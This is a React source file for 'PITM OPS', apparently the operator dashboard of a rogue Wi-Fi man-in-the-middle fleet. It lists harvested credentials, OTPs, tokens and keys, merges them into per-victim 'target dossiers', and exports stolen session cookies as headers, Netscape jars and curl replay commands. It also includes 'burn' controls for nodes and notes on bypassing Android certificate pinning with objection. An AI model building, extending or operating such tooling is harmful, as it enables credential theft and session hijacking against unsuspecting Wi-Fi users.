import { useCallback, useEffect, useMemo, useState } from "react";
import {
  api,
  loadConfig,
  saveConfig,
  loadUi,
  saveUi,
  fmtTs,
  copyText,
  cookiesToNetscape,
  cookieMapToHeader,
  curlReplay,
} from "./api.js";

const VIEWS = [
  { id: "dashboard", label: "Dashboard" },
  { id: "pis", label: "Fleet" },
  { id: "data", label: "Telemetry" },
  { id: "cookies", label: "Cookies" },
  { id: "dossier", label: "Dossier" },
  { id: "stats", label: "Stats" },
  { id: "notes", label: "Lab notes" },
  { id: "settings", label: "Settings" },
];

function Toast({ msg }) {
  if (!msg) return null;
  return <div className="toast show">{msg}</div>;
}

function StatusDot({ on }) {
  return <span className={`dot ${on ? "on" : ""}`} />;
}

export default function App() {
  const [view, setView] = useState("dashboard");
  const [toast, setToast] = useState("");
  const [cfg, setCfg] = useState(loadConfig());
  const [ui, setUi] = useState(loadUi());
  const cfgOk = !!(cfg.workerUrl && cfg.apiKey);

  const [pis, setPis] = useState([]);
  const [rows, setRows] = useState([]);
  const [stats, setStats] = useState([]);
  const [cookieSites, setCookieSites] = useState([]);
  const [dossier, setDossier] = useState(null);
  const [dossierTid, setDossierTid] = useState("");
  const [lastSync, setLastSync] = useState(null);
  const [syncing, setSyncing] = useState(false);
  const [health, setHealth] = useState(null);
  const [installEvt, setInstallEvt] = useState(null);
  const [filters, setFilters] = useState({
    site: "",
    pi: "",
    tid: "",
    type: "",
    q: "",
    min_priority: "",
  });

  const flash = (m) => {
    setToast(m);
    setTimeout(() => setToast(""), 2200);
  };

  const onlineCount = useMemo(() => pis.filter((p) => p.online).length, [pis]);

  useEffect(() => {
    document.documentElement.dataset.theme = ui.theme || "dark";
    document.documentElement.dataset.density = ui.density || "comfortable";
    saveUi(ui);
  }, [ui]);

  useEffect(() => {
    const handler = (e) => {
      e.preventDefault();
      setInstallEvt(e);
    };
    window.addEventListener("beforeinstallprompt", handler);
    return () => window.removeEventListener("beforeinstallprompt", handler);
  }, []);

  const loadPis = useCallback(async () => {
    if (!cfgOk) return;
    setPis((await api.pis()) || []);
  }, [cfgOk]);

  const loadStats = useCallback(async () => {
    if (!cfgOk) return;
    setStats((await api.stats()) || []);
  }, [cfgOk]);

  const loadCookies = useCallback(async () => {
    if (!cfgOk) return;
    setCookieSites((await api.cookies(filters.site || undefined)) || []);
  }, [cfgOk, filters.site]);

  const runQuery = useCallback(
    async (extra = {}) => {
      if (!cfgOk) return;
      const params = { limit: 300, ...filters, ...extra };
      Object.keys(params).forEach((k) => {
        if (!params[k]) delete params[k];
      });
      setRows((await api.query(params)) || []);
    },
    [cfgOk, filters]
  );

  const syncAll = useCallback(async () => {
    if (!cfgOk) return;
    setSyncing(true);
    try {
      const jobs = [loadPis(), loadStats(), api.health().then(setHealth).catch(() => setHealth(null))];
      if (view === "data" || view === "dashboard") jobs.push(runQuery());
      if (view === "cookies") jobs.push(loadCookies());
      await Promise.all(jobs);
      setLastSync(new Date());
    } catch (e) {
      flash(e.message || String(e));
    } finally {
      setSyncing(false);
    }
  }, [cfgOk, loadPis, loadStats, loadCookies, runQuery, view]);

  useEffect(() => {
    if (!cfgOk || !ui.auto) return;
    syncAll();
    const t = setInterval(syncAll, 8000);
    return () => clearInterval(t);
  }, [cfgOk, ui.auto, syncAll]);

  async function openDossier(tid) {
    const id = (tid || dossierTid || filters.tid || "").trim();
    if (!id) return flash("tid required");
    try {
      setDossier(await api.dossier(id));
      setDossierTid(id);
      setView("dossier");
    } catch (e) {
      flash(e.message);
    }
  }

  async function doBurn(hostname) {
    if (!confirm(`Request burn for ${hostname}?`)) return;
    try {
      const r = await api.burn(hostname);
      await copyText(r.ssh_cmd || "");
      flash("Burn recorded — SSH command copied");
      syncAll();
    } catch (e) {
      flash(e.message);
    }
  }

  function saveSettings() {
    saveConfig(cfg);
    flash("Configuration saved");
    setTimeout(() => syncAll(), 120);
  }

  async function installPwa() {
    if (!installEvt) return flash("Install not available in this browser yet");
    installEvt.prompt();
    const choice = await installEvt.userChoice;
    setInstallEvt(null);
    flash(choice.outcome === "accepted" ? "Install accepted" : "Install dismissed");
  }

  return (
    <div id="app">
      <aside className="sidebar">
        <div className="brand">
          PITM <span>OPS</span>
        </div>
        <div className="side-status">
          <StatusDot on={cfgOk && health?.ok && onlineCount > 0} />
          <span>
            {!cfgOk
              ? "not configured"
              : health && !health.ok
                ? "API degraded"
                : `${onlineCount} online`}
          </span>
        </div>
        {VIEWS.map((v) => (
          <button
            key={v.id}
            className={`nav-btn ${view === v.id ? "active" : ""}`}
            onClick={() => setView(v.id)}
          >
            {v.label}
          </button>
        ))}
        <div className="side-foot">
          <label className="toggle">
            <input
              type="checkbox"
              checked={!!ui.auto}
              onChange={(e) => setUi({ ...ui, auto: e.target.checked })}
            />
            Auto-sync 8s
          </label>
          <label className="toggle">
            <input
              type="checkbox"
              checked={ui.theme === "light"}
              onChange={(e) => setUi({ ...ui, theme: e.target.checked ? "light" : "dark" })}
            />
            Light theme
          </label>
          <label className="toggle">
            <input
              type="checkbox"
              checked={ui.density === "compact"}
              onChange={(e) =>
                setUi({ ...ui, density: e.target.checked ? "compact" : "comfortable" })
              }
            />
            Dense NOC tables
          </label>
          {installEvt && (
            <button className="btn primary block" onClick={installPwa}>
              Install app
            </button>
          )}
          <div className="meta">
            {syncing ? "syncing…" : lastSync ? `synced ${lastSync.toLocaleTimeString()}` : "idle"}
          </div>
        </div>
      </aside>

      <section className="main">
        <header className="topbar">
          <div>
            <h1>{VIEWS.find((v) => v.id === view)?.label}</h1>
            <p className="sub">Fleet operations · Worker-backed telemetry</p>
          </div>
          <div className="top-actions">
            <span className={`pill ${onlineCount ? "live" : ""}`}>
              {cfgOk ? `${onlineCount}/${pis.length} online` : "setup required"}
            </span>
            <span className={`pill ${health?.ok ? "live" : ""}`}>
              API {health?.ok ? "up" : cfgOk ? "…" : "—"}
            </span>
          </div>
        </header>

        <div className="content">
          {!cfgOk && view !== "settings" && (
            <div className="banner">
              Configure Worker URL and API key in{" "}
              <button className="linkish" onClick={() => setView("settings")}>
                Settings
              </button>
              .
            </div>
          )}

          {view === "dashboard" && (
            <div className="dash">
              <div className="kpi-row">
                <div className="kpi">
                  <div className="kpi-label">Online</div>
                  <div className="kpi-value">{onlineCount}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">Known nodes</div>
                  <div className="kpi-value">{pis.length}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">Telemetry</div>
                  <div className="kpi-value">{rows.length}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">API</div>
                  <div className="kpi-value" style={{ fontSize: 18 }}>
                    {health?.ok ? "OK" : "—"}
                  </div>
                </div>
              </div>
              <h3 className="section-title">Fleet</h3>
              <div className="cards compact">
                {pis.slice(0, 12).map((p) => (
                  <div className="card" key={p.hostname}>
                    <h3>
                      <StatusDot on={p.online} />
                      {p.hostname}
                    </h3>
                    <div className="meta">
                      clients {p.metrics?.wifi_clients ?? "—"} · load{" "}
                      {p.metrics?.loadavg?.[0] ?? "—"} · mem {p.metrics?.mem_pct ?? "—"}%
                      <br />
                      mitm {p.metrics?.mitm_up ? "up" : "down"} · {fmtTs(p.last_seen)}
                    </div>
                  </div>
                ))}
                {!pis.length && <div className="empty">No nodes yet</div>}
              </div>
              <h3 className="section-title">High-signal</h3>
              <table className="data">
                <thead>
                  <tr>
                    <th>time</th>
                    <th>type</th>
                    <th>site</th>
                    <th>pi</th>
                    <th>data</th>
                  </tr>
                </thead>
                <tbody>
                  {rows
                    .filter((r) =>
                      ["creds", "otp", "tokens", "overlay_creds", "field"].includes(r.type)
                    )
                    .slice(0, 12)
                    .map((r) => (
                      <tr key={r.id || `${r.ts}-${r.type}-${r.tid}`}>
                        <td className="mono">{fmtTs(r.ts)}</td>
                        <td>
                          <span className={`badge ${r.type}`}>{r.type}</span>
                        </td>
                        <td>{r.site}</td>
                        <td className="mono">{r.pi}</td>
                        <td className="mono clamp">
                          {typeof r.data === "string" ? r.data : JSON.stringify(r.data)}
                        </td>
                      </tr>
                    ))}
                </tbody>
              </table>
            </div>
          )}

          {view === "pis" && (
            <div className="cards">
              {!pis.length && <div className="empty">No nodes have checked in.</div>}
              {pis.map((p) => {
                const ssh =
                  p.ssh ||
                  (p.tailscale_ip
                    ? `ssh pitm@${p.tailscale_ip}`
                    : `ssh pitm@${p.hostname}`);
                const m = p.metrics || {};
                return (
                  <div className="card" key={p.hostname}>
                    <h3>
                      <StatusDot on={p.online} />
                      {p.hostname}
                      <span className={`tag ${p.online ? "ok" : ""}`}>
                        {p.online ? "ONLINE" : "offline"}
                      </span>
                    </h3>
                    <div className="meta grid-meta">
                      <span>last_seen</span>
                      <span>{fmtTs(p.last_seen)}</span>
                      <span>tailscale</span>
                      <span>{p.tailscale_ip || "—"}</span>
                      <span>clients</span>
                      <span>{m.wifi_clients ?? "—"}</span>
                      <span>load / mem</span>
                      <span>
                        {m.loadavg?.[0] ?? "—"} / {m.mem_pct ?? "—"}%
                      </span>
                      <span>services</span>
                      <span>
                        mitm {m.mitm_up ? "up" : "down"} · hostapd {m.hostapd_up ? "up" : "down"}
                      </span>
                      <span>ssh</span>
                      <span className="mono">{ssh}</span>
                    </div>
                    <div className="actions">
                      <button
                        className="btn primary"
                        onClick={async () => {
                          await copyText(ssh);
                          flash("SSH copied");
                        }}
                      >
                        Copy SSH
                      </button>
                      <button
                        className="btn"
                        onClick={() => {
                          setFilters((f) => ({ ...f, pi: p.hostname }));
                          setView("data");
                        }}
                      >
                        Telemetry
                      </button>
                      <button className="btn danger" onClick={() => doBurn(p.hostname)}>
                        Burn
                      </button>
                    </div>
                  </div>
                );
              })}
            </div>
          )}

          {view === "data" && (
            <>
              <div className="toolbar">
                <input
                  placeholder="site"
                  value={filters.site}
                  onChange={(e) => setFilters({ ...filters, site: e.target.value })}
                />
                <input
                  placeholder="pi id"
                  value={filters.pi}
                  onChange={(e) => setFilters({ ...filters, pi: e.target.value })}
                />
                <input
                  placeholder="tid"
                  value={filters.tid}
                  onChange={(e) => setFilters({ ...filters, tid: e.target.value })}
                />
                <select
                  value={filters.type}
                  onChange={(e) => setFilters({ ...filters, type: e.target.value })}
                >
                  <option value="">all types</option>
                  <option>keys</option>
                  <option>creds</option>
                  <option>field</option>
                  <option>otp</option>
                  <option>cookies</option>
                  <option>storage</option>
                  <option>tokens</option>
                  <option>overlay_creds</option>
                  <option>beacon</option>
                </select>
                <select
                  value={filters.min_priority}
                  onChange={(e) => setFilters({ ...filters, min_priority: e.target.value })}
                >
                  <option value="">any priority</option>
                  <option value="40">≥ 40</option>
                  <option value="60">≥ 60</option>
                  <option value="80">≥ 80</option>
                </select>
                <input
                  placeholder="search…"
                  value={filters.q}
                  onChange={(e) => setFilters({ ...filters, q: e.target.value })}
                />
                <button className="btn primary" onClick={() => runQuery()}>
                  Apply
                </button>
                <button className="btn" onClick={() => openDossier(filters.tid)}>
                  Dossier
                </button>
              </div>
              {!rows.length ? (
                <div className="empty">No rows for current filters</div>
              ) : (
                <table className="data">
                  <thead>
                    <tr>
                      <th>time</th>
                      <th>type</th>
                      <th>site</th>
                      <th>pi</th>
                      <th>tid</th>
                      <th>ip</th>
                      <th>data</th>
                    </tr>
                  </thead>
                  <tbody>
                    {rows.map((r) => (
                      <tr key={r.id || `${r.ts}-${r.type}-${r.tid}-${r.site}`}>
                        <td className="mono">{fmtTs(r.ts)}</td>
                        <td>
                          <span className={`badge ${r.type}`}>{r.type}</span>
                        </td>
                        <td>
                          {r.site}
                          <div className="meta">{r.path}</div>
                        </td>
                        <td className="mono">{r.pi}</td>
                        <td className="mono">
                          <button className="linkish" onClick={() => openDossier(r.tid)}>
                            {r.tid}
                          </button>
                        </td>
                        <td className="mono">{r.ip}</td>
                        <td className="mono clamp">
                          {typeof r.data === "string" ? r.data : JSON.stringify(r.data)}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              )}
            </>
          )}

          {view === "cookies" && (
            <>
              <div className="toolbar">
                <input
                  placeholder="filter site (normalized)"
                  value={filters.site}
                  onChange={(e) => setFilters({ ...filters, site: e.target.value })}
                />
                <button className="btn primary" onClick={() => loadCookies()}>
                  Load cookies
                </button>
              </div>
              <div className="cards">
                {!cookieSites.length && (
                  <div className="empty">No cookie aggregates yet</div>
                )}
                {cookieSites.map((s) => {
                  const header = cookieMapToHeader(s.cookies);
                  const netscape = cookiesToNetscape(header, s.site);
                  const curl = curlReplay(s.site, s.cookies);
                  return (
                    <div className="card" key={s.site}>
                      <h3>{s.site}</h3>
                      <div className="meta">
                        {s.samples} samples · latest {fmtTs(s.latest_ts)} ·{" "}
                        {Object.keys(s.cookies || {}).length} keys
                      </div>
                      <pre className="mono cookie-pre">{header || "(empty)"}</pre>
                      <div className="actions">
                        <button
                          className="btn primary"
                          onClick={async () => {
                            await copyText(header);
                            flash("Cookie header copied");
                          }}
                        >
                          Copy header
                        </button>
                        <button
                          className="btn"
                          onClick={async () => {
                            await copyText(netscape);
                            flash("Netscape jar copied");
                          }}
                        >
                          Netscape
                        </button>
                        <button
                          className="btn"
                          onClick={async () => {
                            await copyText(curl);
                            flash("curl replay copied");
                          }}
                        >
                          curl session
                        </button>
                      </div>
                    </div>
                  );
                })}
              </div>
            </>
          )}

          {view === "dossier" && (
            <div>
              <div className="toolbar">
                <input
                  placeholder="target tid"
                  value={dossierTid}
                  onChange={(e) => setDossierTid(e.target.value)}
                />
                <button className="btn primary" onClick={() => openDossier()}>
                  Load dossier
                </button>
              </div>
              {!dossier ? (
                <div className="empty">Enter a tid to build a merged target profile</div>
              ) : (
                <div className="card dossier">
                  <h3>Target {dossier.tid}</h3>
                  <div className="meta">sites: {(dossier.sites || []).join(", ") || "—"}</div>
                  <div className="dossier-grid">
                    <div>
                      <h4>Credentials</h4>
                      <pre className="mono">{JSON.stringify(dossier.creds, null, 2)}</pre>
                    </div>
                    <div>
                      <h4>Cookies</h4>
                      <pre className="mono">{JSON.stringify(dossier.cookies, null, 2)}</pre>
                    </div>
                    <div>
                      <h4>Keys</h4>
                      <pre className="mono">{JSON.stringify(dossier.keys, null, 2)}</pre>
                    </div>
                  </div>
                </div>
              )}
            </div>
          )}

          {view === "stats" && (
            <table className="data">
              <thead>
                <tr>
                  <th>type</th>
                  <th>site</th>
                  <th>pi</th>
                  <th>count</th>
                  <th>max pri</th>
                </tr>
              </thead>
              <tbody>
                {(stats || []).map((r, i) => (
                  <tr key={i}>
                    <td>{r.type}</td>
                    <td>{r.site}</td>
                    <td className="mono">{r.pi}</td>
                    <td>{r.c}</td>
                    <td>{r.max_pri}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          )}

          {view === "notes" && (
            <div className="card" style={{ maxWidth: 720 }}>
              <h3>Certificate pinning (lab)</h3>
              <pre className="mono" style={{ whiteSpace: "pre-wrap" }}>
{`Android (rooted/emulator):
  objection -g <package> explore
  android sslpinning disable

Browser traffic after CA install is the reliable path.
Pinned native apps need device control.`}
              </pre>
            </div>
          )}

          {view === "settings" && (
            <div className="settings card" style={{ maxWidth: 640 }}>
              <label>Worker URL</label>
              <input
                value={cfg.workerUrl || ""}
                onChange={(e) => setCfg({ ...cfg, workerUrl: e.target.value })}
                placeholder="https://pitm-api.xxx.workers.dev"
              />
              <label>API key</label>
              <input
                value={cfg.apiKey || ""}
                onChange={(e) => setCfg({ ...cfg, apiKey: e.target.value })}
                placeholder="wrangler secret API_KEY"
              />
              <div style={{ marginTop: 16, display: "flex", gap: 8, flexWrap: "wrap" }}>
                <button className="btn primary" onClick={saveSettings}>
                  Save configuration
                </button>
                <button
                  className="btn"
                  onClick={async () => {
                    try {
                      const r = await api.purge();
                      flash(`Retention purge: ${JSON.stringify(r)}`);
                    } catch (e) {
                      flash(e.message);
                    }
                  }}
                >
                  Run 7-day purge now
                </button>
              </div>
              <p className="meta" style={{ marginTop: 16 }}>
                Auto-sync keeps fleet and telemetry current. Install as PWA when the browser
                offers it. Default SSH user: <span className="mono">pitm</span>
              </p>
            </div>
          )}
        </div>
      </section>
      <Toast msg={toast} />
    </div>
  );
}
